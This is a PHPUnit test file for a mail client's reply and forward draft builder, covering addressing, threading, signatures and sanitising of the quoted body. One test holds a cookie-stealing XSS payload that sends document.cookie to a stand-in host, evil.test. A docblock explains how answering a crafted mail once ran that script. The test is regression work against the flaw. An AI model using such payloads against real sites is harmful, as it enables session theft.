<?php

declare(strict_types=1);

namespace App\Tests\Service\Mail;

use App\Domain\Enum\Account\EmailAliasSource;
use App\Domain\Enum\Account\EmailAliasStatus;
use App\Entity\Mail\Account;
use App\Entity\Mail\EmailAlias;
use App\Entity\Mail\Message;
use App\Entity\Mail\MessageThread;
use App\Entity\User\User;
use App\Service\Mail\MailBodySanitizer;
use App\Service\Mail\ReplyDraftBuilder;
use App\Service\Mail\SignatureProvider;
use DateTimeImmutable;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;
use Psr\Log\NullLogger;
use Symfony\Component\Routing\Generator\UrlGeneratorInterface;

/**
 * What a reply *is*, pinned away from the controller it used to live in.
 *
 * These matter beyond the extraction: JmapDraftWriter answers the same question
 * for every non-browser client and its docblock admits to being a copy. Whatever
 * the two are supposed to agree on has to be written down somewhere before it
 * can be shared, and this is that.
 */
final class ReplyDraftBuilderTest extends TestCase
{
    private ReplyDraftBuilder $builder;

    protected function setUp(): void
    {
        // The real sanitiser, over a stub router. It is reached twice now: when
        // a signature is written, and — since the quote stopped being raw — on
        // every quoted body. The URL generator behind it exists solely for the
        // cid resolution a fragment never does.
        $sanitizer = new MailBodySanitizer(
            self::createStub(UrlGeneratorInterface::class),
            new NullLogger(),
        );

        $this->builder = new ReplyDraftBuilder(new SignatureProvider($sanitizer), $sanitizer);
    }

    // ── addressing ───────────────────────────────────────────────────────────

    public function testAReplyGoesBackToTheSenderAlone(): void
    {
        $draft = $this->builder->reply($this->original(), $this->account());

        self::assertSame([['name' => 'Katharina', 'address' => 'k@example.test']], $draft->toAddresses);
        self::assertSame([], $draft->ccAddresses);
    }

    /** Reply-To is where the sender asked answers to go; From is only the fallback. */
    public function testAReplyGoesToTheReplyToAddressWhenThereIsOne(): void
    {
        $original          = $this->original();
        $original->headers = ['Reply-To' => 'Support <help@example.test>'];

        $draft = $this->builder->reply($original, $this->account());

        self::assertSame([['name' => 'Support', 'address' => 'help@example.test']], $draft->toAddresses);
    }

    /** Answering your own sent mail continues the conversation with its recipients. */
    public function testReplyingToYourOwnMessageAddressesItsRecipients(): void
    {
        $original              = $this->original();
        $original->fromName    = 'Me';
        $original->fromAddress = 'me@example.test';

        $reply    = $this->builder->reply($original, $this->account());
        $replyAll = $this->builder->reply($original, $this->account(), replyAll: true);

        self::assertSame([['name' => 'Tanja', 'address' => 'tanja@example.test']], $reply->toAddresses);
        self::assertSame([], $reply->ccAddresses);
        self::assertSame([['name' => 'Tanja', 'address' => 'tanja@example.test']], $replyAll->toAddresses);
        self::assertSame([['name' => '', 'address' => 'cc@example.test']], $replyAll->ccAddresses);
    }

    public function testReplyAllCopiesEveryoneElseIn(): void
    {
        $draft = $this->builder->reply($this->original(), $this->account(), replyAll: true);

        self::assertSame(
            [['name' => 'Tanja', 'address' => 'tanja@example.test'], ['name' => '', 'address' => 'cc@example.test']],
            $draft->ccAddresses,
        );
    }

    /**
     * The one case that makes reply-all worth testing: answering everyone must
     * not put the sender in their own Cc, and a header spells an address in
     * whatever case it likes. `ownedAddresses` lowercases, so the comparison
     * has to as well — this fails if either side stops.
     */
    public function testReplyAllLeavesTheSenderOutWhateverCaseTheHeaderUsed(): void
    {
        $original                = $this->original();
        $original->toAddresses[] = ['name' => 'Me', 'address' => 'ME@Example.TEST'];

        $draft = $this->builder->reply($original, $this->account(), replyAll: true);

        $addresses = array_map(strtolower(...), array_column($draft->ccAddresses, 'address'));
        self::assertNotContains('me@example.test', $addresses, 'the sender was copied on their own reply');
    }

    // ── whether Reply all is offered (#1139) ─────────────────────────────────

    public function testReplyAllIsOfferedWhenItCopiesSomeoneIn(): void
    {
        self::assertTrue($this->builder->replyAllAdds($this->original()));
    }

    /**
     * The report: a mail to two of the reader's own addresses counted as two
     * recipients, showed Reply all, and built a plain reply — both addresses
     * are the reader's and leave the Cc. Neither alias is the account's main
     * address, so this fails if only that one is recognised.
     */
    public function testReplyAllIsNotOfferedForAMailThatOnlyReachedTheReaderTwice(): void
    {
        $account = $this->account();
        $account->addAlias(new EmailAlias($account, 'me@example.test', EmailAliasSource::Manual, EmailAliasStatus::Primary));
        $account->addAlias(new EmailAlias($account, 'sales@example.test', EmailAliasSource::Manual, EmailAliasStatus::Active));

        $original              = $this->original();
        $original->account     = $account;
        $original->toAddresses = [
            ['name' => '', 'address' => 'me@example.test'],
            ['name' => '', 'address' => 'Sales@Example.test'],
        ];
        $original->ccAddresses = [];

        self::assertFalse($this->builder->replyAllAdds($original));
        self::assertSame([], $this->builder->reply($original, $account, replyAll: true)->ccAddresses, 'the draft agrees');
    }

    /** A sender who copied themselves in is already who Reply answers. */
    public function testReplyAllIsNotOfferedWhenTheOnlyOtherRecipientIsTheSender(): void
    {
        $original              = $this->original();
        $original->toAddresses = [['name' => 'Me', 'address' => 'me@example.test']];
        $original->ccAddresses = [['name' => 'Katharina', 'address' => 'k@example.test']];

        self::assertFalse($this->builder->replyAllAdds($original));
    }

    public function testReplyAllIsOfferedOnYourOwnSentMailWithACc(): void
    {
        $original              = $this->original();
        $original->fromAddress = 'me@example.test';

        self::assertTrue($this->builder->replyAllAdds($original));

        $original->ccAddresses = [];

        self::assertFalse($this->builder->replyAllAdds($original), 'Reply already answers everyone in To');
    }

    public function testAForwardIsAddressedToNobody(): void
    {
        self::assertSame([], $this->builder->forward($this->original())->toAddresses);
    }

    /**
     * #1237. A reply says where answers to it go by the From address's own
     * default — never by the original's Reply-To, which was the other
     * sender's and is where this reply is sent.
     */
    public function testAReplyTakesItsOwnDefaultReplyToAndNotTheOriginals(): void
    {
        $account = $this->account();
        $account->setSetting(Account::SETTING_DEFAULT_REPLY_TO, ['team@example.test']);

        $original          = $this->original();
        $original->headers = ['Reply-To' => 'help@example.test'];

        $team = [['name' => null, 'address' => 'team@example.test']];

        self::assertSame($team, $this->builder->reply($original, $account)->replyToAddresses);
        self::assertNull($this->builder->reply($original, $this->account())->replyToAddresses);
    }

    public function testAForwardTakesTheDefaultReplyToToo(): void
    {
        $original = $this->original();
        $original->account->setSetting(Account::SETTING_DEFAULT_REPLY_TO, ['team@example.test']);

        self::assertSame([['name' => null, 'address' => 'team@example.test']], $this->builder->forward($original)->replyToAddresses);
    }

    // ── subject ──────────────────────────────────────────────────────────────

    public function testAReplyPrefixesTheSubject(): void
    {
        self::assertSame('Re: Interview', $this->builder->reply($this->original(), $this->account())->subject);
    }

    public function testAReplyToAReplyDoesNotStackPrefixes(): void
    {
        $original          = $this->original();
        $original->subject = 'Re: Interview';

        self::assertSame('Re: Interview', $this->builder->reply($original, $this->account())->subject);
    }

    /**
     * Forwarding a reply is a different act from replying again, so unlike Re
     * the Fwd prefix stacks. "Fwd: Re: x" is information, not noise.
     */
    public function testForwardingAReplyKeepsBothPrefixes(): void
    {
        $original          = $this->original();
        $original->subject = 'Re: Interview';

        self::assertSame('Fwd: Re: Interview', $this->builder->forward($original)->subject);
    }

    public function testAnEmptySubjectStillGetsAPrefix(): void
    {
        $original          = $this->original();
        $original->subject = null;

        self::assertSame('Re: ', $this->builder->reply($original, $this->account())->subject);
    }

    // ── threading ────────────────────────────────────────────────────────────

    public function testAReplyInheritsTheReferenceChainAndAddsTheOriginal(): void
    {
        $draft = $this->builder->reply($this->original(), $this->account());

        self::assertSame(['<older@example.test>', '<orig@example.test>'], $draft->references);
        self::assertSame(['<orig@example.test>'], $draft->inReplyTo);
    }

    /**
     * A message synced without a Message-ID would otherwise contribute a null
     * to the chain, which is worse than a short chain.
     */
    public function testAMessageWithNoIdContributesNothingToTheChain(): void
    {
        $original            = $this->original();
        $original->messageId = null;

        $draft = $this->builder->reply($original, $this->account());

        self::assertSame(['<older@example.test>'], $draft->references);
        self::assertSame([], $draft->inReplyTo);
    }

    public function testAReplyStaysInTheConversationAndAForwardStartsOne(): void
    {
        $thread             = new MessageThread();
        $original           = $this->original();
        $original->thread   = $thread;

        self::assertSame($thread, $this->builder->reply($original, $this->account())->thread);
        self::assertNull($this->builder->forward($original)->thread, 'a forward joined the thread it quotes');
    }

    /**
     * The first autosave of a reply POSTs to a route with no message id, so
     * the server builds a brand new Message and has to put it back where the
     * reply belongs. Without this the reply arrived as a conversation of its
     * own, addressed to the right person and threaded nowhere.
     */
    public function testAReplyRebuiltByAnAutosaveIsPutBackIntoTheConversation(): void
    {
        $thread           = new MessageThread();
        $original         = $this->original();
        $original->thread = $thread;

        $draft = new Message();

        $this->builder->linkToOriginal($draft, $original);

        self::assertSame($thread, $draft->thread);
        self::assertSame(['<orig@example.test>'], $draft->inReplyTo);
        self::assertSame(['<older@example.test>', '<orig@example.test>'], $draft->references);
    }

    /**
     * A draft that already names what it answers keeps its own chain: it was
     * linked when the window opened, and re-deriving it is at best a no-op.
     */
    public function testADraftThatAlreadyNamesWhatItAnswersIsLeftAlone(): void
    {
        $draft             = new Message();
        $draft->inReplyTo  = ['<something-else@example.test>'];
        $draft->references = ['<something-else@example.test>'];

        $this->builder->linkToOriginal($draft, $this->original());

        self::assertSame(['<something-else@example.test>'], $draft->inReplyTo);
        self::assertSame(['<something-else@example.test>'], $draft->references);
    }

    // ── quoting ──────────────────────────────────────────────────────────────

    /**
     * data-quoted marks the whole block so the editor can collapse it and the
     * autosave guard can tell the user's writing from the mail they answer.
     */
    public function testTheQuotedBlockIsMarkedForTheEditor(): void
    {
        self::assertStringContainsString(
            'data-quoted="1"',
            (string) $this->builder->reply($this->original(), $this->account())->bodyHtml,
        );
    }

    public function testAPlainTextOriginalIsStillQuoted(): void
    {
        $original           = $this->original();
        $original->bodyHtml = null;
        $original->bodyText = "line one\nline two";

        $body = (string) $this->builder->reply($original, $this->account())->bodyHtml;

        self::assertStringContainsString('line one', $body);
        self::assertStringContainsString('<br', $body, 'newlines were dropped rather than broken');
    }

    public function testAQuotedSenderNameCannotInjectMarkup(): void
    {
        $original           = $this->original();
        $original->fromName = '<script>alert(1)</script>';

        $body = (string) $this->builder->reply($original, $this->account())->bodyHtml;

        self::assertStringNotContainsString('<script>', $body);
    }

    /**
     * The sender's BODY cannot inject markup either — which is the half that
     * was missing.
     *
     * testAQuotedSenderNameCannotInjectMarkup above has guarded the attribution
     * line since this class was written, and it passed throughout: the name is
     * escaped, the date is escaped, the addresses are escaped. Every string
     * around the quote was handled and the quote itself was pasted in raw, out
     * of `bodyHtml` — the unsanitised field — into a draft the compose window
     * writes into the app's own document with `|raw`.
     *
     * So the attack was: send a mail, wait for the reply. Reading it was safe;
     * answering it ran the script in a session that can read every mail in the
     * account and mint an API token that survives a password change.
     *
     * Data-provided over the three entry points because they are three methods
     * that each call quote() separately, and a fix applied to one of them would
     * otherwise look complete.
     */
    #[DataProvider('answeringMethods')]
    public function testAQuotedBodyCannotInjectScript(string $method): void
    {
        $original           = $this->original();
        $original->bodyHtml = '<p>Rechnung <img src=x onerror="alert(1)"> anbei</p>'
            . '<script>fetch("//evil.test?c="+document.cookie)</script>';

        $draft = 'forward' === $method
            ? $this->builder->forward($original)
            : $this->builder->reply($original, $this->account(), replyAll: 'replyAll' === $method);

        $body = (string) $draft->bodyHtml;

        self::assertStringNotContainsString('<script', $body, 'a script tag survived into the draft');
        self::assertStringNotContainsString('onerror', $body, 'an event handler survived into the draft');
        self::assertStringNotContainsString('evil.test', $body);
    }

    /**
     * And the quote is still a quote afterwards.
     *
     * The cheap way to pass the test above is to drop the body, which would
     * trade a security hole for a mail client that cannot quote. The words
     * survive, the markup around them survives, only what executes is gone.
     */
    public function testSanitisingTheQuoteKeepsTheQuote(): void
    {
        $original           = $this->original();
        $original->bodyHtml = '<p>Moin <b>Paul</b>, <a href="https://example.test/x">hier</a>'
            . ' <img src="https://example.test/logo.png"> <img src=x onerror="alert(1)"></p>';

        $body = (string) $this->builder->reply($original, $this->account())->bodyHtml;

        self::assertStringContainsString('Moin', $body);
        self::assertStringContainsString('<b>Paul</b>', $body);
        self::assertStringContainsString('https://example.test/x', $body);
        self::assertStringContainsString('https://example.test/logo.png', $body);
        self::assertStringNotContainsString('onerror', $body);
    }

    /** @return iterable<string, array{string}> */
    public static function answeringMethods(): iterable
    {
        yield 'reply'     => ['reply'];
        yield 'reply-all' => ['replyAll'];
        yield 'forward'   => ['forward'];
    }

    public function testAForwardCarriesTheOriginalHeadersIntoTheBody(): void
    {
        $body = (string) $this->builder->forward($this->original())->bodyHtml;

        self::assertStringContainsString('Forwarded message', $body);
        self::assertStringContainsString('Interview', $body);
        self::assertStringContainsString('tanja@example.test', $body);
    }

    // ── fixture ──────────────────────────────────────────────────────────────

    private function original(): Message
    {
        $message              = new Message();
        $message->account     = $this->account();
        $message->subject     = 'Interview';
        $message->fromName    = 'Katharina';
        $message->fromAddress = 'k@example.test';
        $message->messageId   = '<orig@example.test>';
        $message->references  = ['<older@example.test>'];
        $message->receivedAt  = new DateTimeImmutable('2026-08-03 09:00:00');
        $message->bodyHtml    = '<p>Moin Paul</p>';
        $message->toAddresses = [
            ['name' => 'Me', 'address' => 'me@example.test'],
            ['name' => 'Tanja', 'address' => 'tanja@example.test'],
        ];
        $message->ccAddresses = [['name' => '', 'address' => 'cc@example.test']];

        return $message;
    }

    // ── signature ────────────────────────────────────────────────────────────

    /**
     * A signed account signs its replies, ABOVE the quote.
     *
     * The ordering is the assertion, not the presence: below the quoted
     * original a signature is a footnote under someone else's mail, and on a
     * long thread it ends up several screens from anything the sender wrote.
     */
    public function testAReplyIsSignedAboveTheQuotedOriginal(): void
    {
        $account = $this->signedAccount('<p>— Paul</p>');

        $html = (string) $this->builder->reply($this->original(), $account)->bodyHtml;

        self::assertStringContainsString('data-pl-signature', $html);
        self::assertLessThan(
            (int) strpos($html, 'data-quoted'),
            (int) strpos($html, 'data-pl-signature'),
            'The signature must come before the quoted original, not after it.',
        );
    }

    /**
     * A forward is NOT signed, even on a signed account — deliberately the
     * opposite of the reply above. The forward's content is the mail being
     * passed on; a signature block would outweigh the sender's own words on
     * nearly every one, and deleting it was the first edit most forwards
     * started with. The quote must still open with the empty writing
     * paragraph so the caret has somewhere to land.
     */
    public function testAForwardCarriesNoSignatureEvenOnASignedAccount(): void
    {
        $original          = $this->original();
        $original->account = $this->signedAccount('<p>— Paul</p>');

        $html = (string) $this->builder->forward($original)->bodyHtml;

        self::assertStringNotContainsString('data-pl-signature', $html);
        self::assertStringContainsString('data-quoted', $html);
        self::assertStringStartsWith('<div><br></div>', trim($html), 'the writing space must lead the body');
    }

    /** #695: a reply opens with the account's reply signature, not its new-mail one. */
    public function testAReplyIsSignedWithTheReplySignatureWhereTheAccountHasOne(): void
    {
        $account = $this->signedAccount('<p>Paul Smith, Acme Ltd, +1 555</p>');
        $account->setSetting(Account::SETTING_REPLY_SIGNATURE, '<p>— P.</p>');

        $html = (string) $this->builder->reply($this->original(), $account)->bodyHtml;

        self::assertStringContainsString('— P.', $html);
        self::assertStringNotContainsString('Acme Ltd', $html);
    }

    public function testAnUnsignedAccountAddsNoSignatureBlockAtAll(): void
    {
        self::assertStringNotContainsString(
            'data-pl-signature',
            (string) $this->builder->reply($this->original(), $this->account())->bodyHtml,
        );
    }

    // ── the address it answers from ──────────────────────────────────────────

    /** ReplyFromResolverTest has the rules; this is that the draft carries the answer. */
    public function testAReplyIsAddressedFromTheAliasTheOriginalWasSentTo(): void
    {
        $account = $this->account();
        $account->addAlias(new EmailAlias($account, 'me@example.test', EmailAliasSource::Manual, EmailAliasStatus::Primary));
        $sales = new EmailAlias($account, 'sales@example.test', EmailAliasSource::Manual, EmailAliasStatus::Active);
        $account->addAlias($sales);

        $original              = $this->original();
        $original->toAddresses = [['name' => '', 'address' => 'sales@example.test']];

        self::assertSame('sales@example.test', $this->builder->reply($original, $account)->fromAddress);
    }

    public function testAReplyToMailThatNamesNoAddressOfOursLeavesFromUnset(): void
    {
        $original              = $this->original();
        $original->toAddresses = [['name' => '', 'address' => 'list@elsewhere.test']];
        $original->ccAddresses = [];

        self::assertNull($this->builder->reply($original, $this->account())->fromAddress);
    }

    /** yo@shop.test is in no list of aliases, and is still the user: not in their own Cc. */
    public function testAReplyAllLeavesOutTheCatchAllAddressTheMailCameInFor(): void
    {
        $account                  = $this->account();
        $account->catchAllDomains = ['shop.test'];

        $original              = $this->original();
        $original->account     = $account;
        $original->toAddresses = [
            ['name' => '', 'address' => 'yo@shop.test'],
            ['name' => 'Tanja', 'address' => 'tanja@example.test'],
        ];

        $draft = $this->builder->reply($original, $account, replyAll: true);

        self::assertSame('yo@shop.test', $draft->fromAddress);
        self::assertSame(
            ['tanja@example.test', 'cc@example.test'],
            array_column($draft->ccAddresses ?? [], 'address'),
        );
    }

    /**
     * A catch-all catches what has no mailbox; Anna has one. The delivery
     * header says the mail came in for yo@, so Anna is a colleague and stays
     * in the reply-all instead of being dropped as though she were the user.
     */
    public function testAReplyAllKeepsAColleagueAtTheCatchAllDomain(): void
    {
        $account                  = $this->account();
        $account->catchAllDomains = ['shop.test'];

        $original              = $this->original();
        $original->account     = $account;
        $original->headers     = ['Delivered-To' => 'yo@shop.test'];
        $original->toAddresses = [
            ['name' => '', 'address' => 'yo@shop.test'],
            ['name' => 'Anna', 'address' => 'anna@shop.test'],
        ];

        $draft = $this->builder->reply($original, $account, replyAll: true);

        self::assertSame('yo@shop.test', $draft->fromAddress);
        self::assertSame(
            ['anna@shop.test', 'cc@example.test'],
            array_column($draft->ccAddresses ?? [], 'address'),
        );
    }

    /** Mail from a colleague at the catch-all domain is answered TO them, not treated as the user's own. */
    public function testMailFromAColleagueAtTheCatchAllDomainIsAnsweredToThem(): void
    {
        $account                  = $this->account();
        $account->catchAllDomains = ['shop.test'];

        $original              = $this->original();
        $original->account     = $account;
        $original->fromName    = 'Anna';
        $original->fromAddress = 'anna@shop.test';

        $draft = $this->builder->reply($original, $account);

        self::assertSame([['name' => 'Anna', 'address' => 'anna@shop.test']], $draft->toAddresses);
        self::assertNotSame('anna@shop.test', $draft->fromAddress);
    }

    // ── default Bcc (#692) ───────────────────────────────────────────────────

    public function testAReplyAReplyAllAndAForwardAllCarryTheDefaultBcc(): void
    {
        $original          = $this->original();
        $original->account = $this->account();
        $original->account->setSetting(Account::SETTING_DEFAULT_BCC, ['backup@example.test']);

        $expected = [['name' => null, 'address' => 'backup@example.test']];

        self::assertSame($expected, $this->builder->reply($original, $original->account)->bccAddresses);
        self::assertSame($expected, $this->builder->reply($original, $original->account, replyAll: true)->bccAddresses);
        self::assertSame($expected, $this->builder->forward($original)->bccAddresses);
    }

    /** Replying to all when the backup was in Cc keeps it in Cc, once. */
    public function testAReplyAllThatAlreadyCopiesTheBackupDoesNotBccItAgain(): void
    {
        $original          = $this->original();
        $original->account = $this->account();
        $original->account->setSetting(Account::SETTING_DEFAULT_BCC, ['cc@example.test']);

        $draft = $this->builder->reply($original, $original->account, replyAll: true);

        self::assertContains(['name' => '', 'address' => 'cc@example.test'], $draft->ccAddresses);
        self::assertNull($draft->bccAddresses);
    }

    private function signedAccount(string $signature): Account
    {
        $account = $this->account();
        $account->setSetting(Account::SETTING_SIGNATURE, $signature);

        return $account;
    }

    /** @param list<string> $owned */
    private function account(array $owned = ['me@example.test']): Account
    {
        $account = new Account();
        $account->usr   = new User();
        $account->email = $owned[0];

        return $account;
    }
}
